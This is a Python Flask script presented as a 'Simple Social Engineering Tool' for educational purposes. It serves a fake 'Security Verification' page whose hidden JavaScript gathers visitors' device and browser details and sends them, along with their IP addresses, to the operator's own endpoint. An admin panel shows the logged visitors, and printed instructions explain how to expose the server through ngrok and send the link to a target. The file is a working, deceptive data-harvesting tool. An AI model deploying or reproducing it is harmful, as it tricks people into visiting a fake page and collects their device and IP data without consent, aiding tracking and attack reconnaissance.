#!/usr/bin/env python3
import os
import sys
import subprocess
import time
import threading
from flask import Flask, request, jsonify
import datetime

# Global variable to store visitor data
visitors = []

app = Flask(__name__)

@app.route('/')
def home():
    """Main phishing page"""
    return '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Security Verification</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <style>
            body {
                font-family: Arial, sans-serif;
                max-width: 600px;
                margin: 100px auto;
                padding: 20px;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                color: white;
            }
            .container {
                background: rgba(255,255,255,0.1);
                padding: 30px;
                border-radius: 15px;
                backdrop-filter: blur(10px);
                text-align: center;
            }
            .loader {
                border: 5px solid #f3f3f3;
                border-radius: 50%;
                border-top: 5px solid #3498db;
                width: 50px;
                height: 50px;
                animation: spin 2s linear infinite;
                margin: 20px auto;
            }
            @keyframes spin {
                0% { transform: rotate(0deg); }
                100% { transform: rotate(360deg); }
            }
        </style>
    </head>
    <body>
        <div class="container">
            <h2>🔒 Security Verification</h2>
            <p>Checking your device compatibility and security...</p>
            <div class="loader"></div>
            <p id="status">Initializing security scan...</p>
        </div>

        <script>
            // Collect device information
            const deviceInfo = {
                screen: `${screen.width}x${screen.height}`,
                platform: navigator.platform,
                language: navigator.language,
                userAgent: navigator.userAgent,
                cookies: navigator.cookieEnabled,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                javaEnabled: navigator.javaEnabled(),
                pdfEnabled: navigator.pdfViewerEnabled,
                hardwareConcurrency: navigator.hardwareConcurrency || 'Unknown',
                deviceMemory: navigator.deviceMemory || 'Unknown'
            };

            // Send data to server
            fetch('/collect', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(deviceInfo)
            })
            .then(response => response.json())
            .then(data => {
                document.getElementById('status').innerHTML = 
                    '<span style="color: #4CAF50;">✅ Security scan completed</span><br>' +
                    '<small>Your device has been verified</small>';
            })
            .catch(error => {
                document.getElementById('status').innerHTML = 
                    '<span style="color: #FF9800;">⚠️ Scan completed with warnings</span>';
            });

            // Update status messages
            const messages = [
                "Checking browser security...",
                "Verifying device compatibility...",
                "Scanning for vulnerabilities...",
                "Finalizing security assessment..."
            ];
            
            let currentMessage = 0;
            setInterval(() => {
                if (currentMessage < messages.length) {
                    document.getElementById('status').textContent = messages[currentMessage];
                    currentMessage++;
                }
            }, 1500);
        </script>
    </body>
    </html>
    '''

@app.route('/collect', methods=['POST'])
def collect_info():
    """Endpoint to collect device information"""
    data = request.json
    
    visitor_data = {
        'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent'),
        'screen': data.get('screen', 'Unknown'),
        'platform': data.get('platform', 'Unknown'),
        'language': data.get('language', 'Unknown'),
        'timezone': data.get('timezone', 'Unknown'),
        'cookies': data.get('cookies', 'Unknown'),
        'hardware': f"{data.get('hardwareConcurrency', 'Unknown')} cores, {data.get('deviceMemory', 'Unknown')}GB RAM"
    }
    
    visitors.append(visitor_data)
    
    # Display in console
    print(f"\n🎯 NEW VISITOR #{len(visitors)}")
    print(f"   📅 Time: {visitor_data['timestamp']}")
    print(f"   🌐 IP: {visitor_data['ip']}")
    print(f"   💻 Platform: {visitor_data['platform']}")
    print(f"   🖥️  Screen: {visitor_data['screen']}")
    print(f"   🗣️  Language: {visitor_data['language']}")
    print(f"   ⏰ Timezone: {visitor_data['timezone']}")
    print(f"   🔧 Hardware: {visitor_data['hardware']}")
    print(f"   🌐 Browser: {visitor_data['user_agent'][:80]}...")
    
    return jsonify({'status': 'success', 'message': 'Device verified successfully'})

@app.route('/admin')
def admin_panel():
    """Web panel to view collected data"""
    html = '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Admin Panel - Simple SE Tool</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
            .container { max-width: 1200px; margin: 0 auto; }
            .header { background: #333; color: white; padding: 20px; border-radius: 10px 10px 0 0; }
            .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 20px; margin: 20px 0; }
            .stat-card { background: white; padding: 20px; border-radius: 10px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); text-align: center; }
            .visitor-list { background: white; padding: 20px; border-radius: 10px; margin-top: 20px; }
            .visitor-item { border-bottom: 1px solid #eee; padding: 15px 0; }
            .visitor-item:last-child { border-bottom: none; }
            .badge { background: #4CAF50; color: white; padding: 2px 8px; border-radius: 10px; font-size: 12px; }
        </style>
    </head>
    <body>
        <div class="container">
            <div class="header">
                <h1>📊 Simple SE Tool - Admin Panel</h1>
                <p>Real-time visitor analytics</p>
            </div>
            
            <div class="stats">
                <div class="stat-card">
                    <h3>👥 Total Visitors</h3>
                    <h2>''' + str(len(visitors)) + '''</h2>
                </div>
                <div class="stat-card">
                    <h3>🕒 Last Activity</h3>
                    <h2>''' + (visitors[-1]['timestamp'] if visitors else 'No data') + '''</h2>
                </div>
                <div class="stat-card">
                    <h3>🌍 Unique IPs</h3>
                    <h2>''' + str(len(set(v['ip'] for v in visitors))) + '''</h2>
                </div>
            </div>
            
            <div class="visitor-list">
                <h3>📋 Visitor Details</h3>
    '''
    
    if visitors:
        for i, visitor in enumerate(reversed(visitors[-10:]), 1):  # Show last 10 visitors
            html += f'''
                <div class="visitor-item">
                    <strong>Visitor #{len(visitors) - (i-1)}</strong>
                    <span class="badge">{visitor['timestamp']}</span>
                    <br>IP: {visitor['ip']} | Platform: {visitor['platform']}
                    <br>Screen: {visitor['screen']} | Language: {visitor['language']}
                    <br>Hardware: {visitor['hardware']}
                </div>
            '''
    else:
        html += '<p>No visitors yet. Share your ngrok URL to start collecting data.</p>'
    
    html += '''
            </div>
        </div>
        <script>
            // Auto-refresh every 5 seconds
            setTimeout(() => { location.reload(); }, 5000);
        </script>
    </body>
    </html>
    '''
    
    return html

def check_requirements():
    """Check if required packages are installed"""
    try:
        import flask
        print("✅ Flask is installed")
        return True
    except ImportError:
        print("❌ Flask is not installed")
        return False

def install_requirements():
    """Install required packages"""
    print("📦 Installing Flask...")
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "flask"])
        print("✅ Flask installed successfully!")
        return True
    except Exception as e:
        print(f"❌ Installation failed: {e}")
        return False

def start_server(port=5000):
    """Start the web server"""
    print(f"🖥️  Starting web server on port {port}...")
    app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

def main():
    print("🚀 Simple Social Engineering Tool")
    print("=" * 60)
    print("⚠️  FOR EDUCATIONAL PURPOSES ONLY")
    print("=" * 60)
    
    # Check requirements
    if not check_requirements():
        print("\nThis is your first time running this tool.")
        choice = input("Do you want to install Flask automatically? (y/n): ")
        if choice.lower() == 'y':
            if not install_requirements():
                print("❌ Please install manually: pip install flask")
                return
        else:
            print("❌ Cannot run without Flask.")
            return
    
    # Start server in background thread
    port = 5000
    server_thread = threading.Thread(target=start_server, args=(port,))
    server_thread.daemon = True
    server_thread.start()
    
    # Wait for server to start
    time.sleep(3)
    
    print(f"\n✅ Local Server Started Successfully!")
    print("=" * 60)
    print(f"🌐 YOUR LOCAL WEB PANEL:")
    print(f"   🔗 http://localhost:{port}")
    print(f"   📊 http://localhost:{port}/admin")
    print("=" * 60)
    
    print("\n📡 NOW SET UP NGROK:")
    print("1. Install ngrok (if not installed):")
    print("   Termux: pkg install ngrok")
    print("   Linux:  Follow instructions at ngrok.com/download")
    print("   Windows: Download from ngrok.com")
    print("\n2. Set your authtoken (optional but recommended):")
    print("   ngrok config add-authtoken YOUR_TOKEN")
    print("\n3. Start ngrok tunnel:")
    print(f"   ngrok http {port}")
    print("\n4. Share the ngrok URL (like https://abc-123.ngrok.io)")
    print("   with your target")
    print("=" * 60)
    
    print("\n📊 Waiting for visitors...")
    print("🛑 Press Ctrl+C to stop the server\n")
    
    try:
        # Keep the main thread alive
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Server stopped!")

if __name__ == "__main__":
    main()
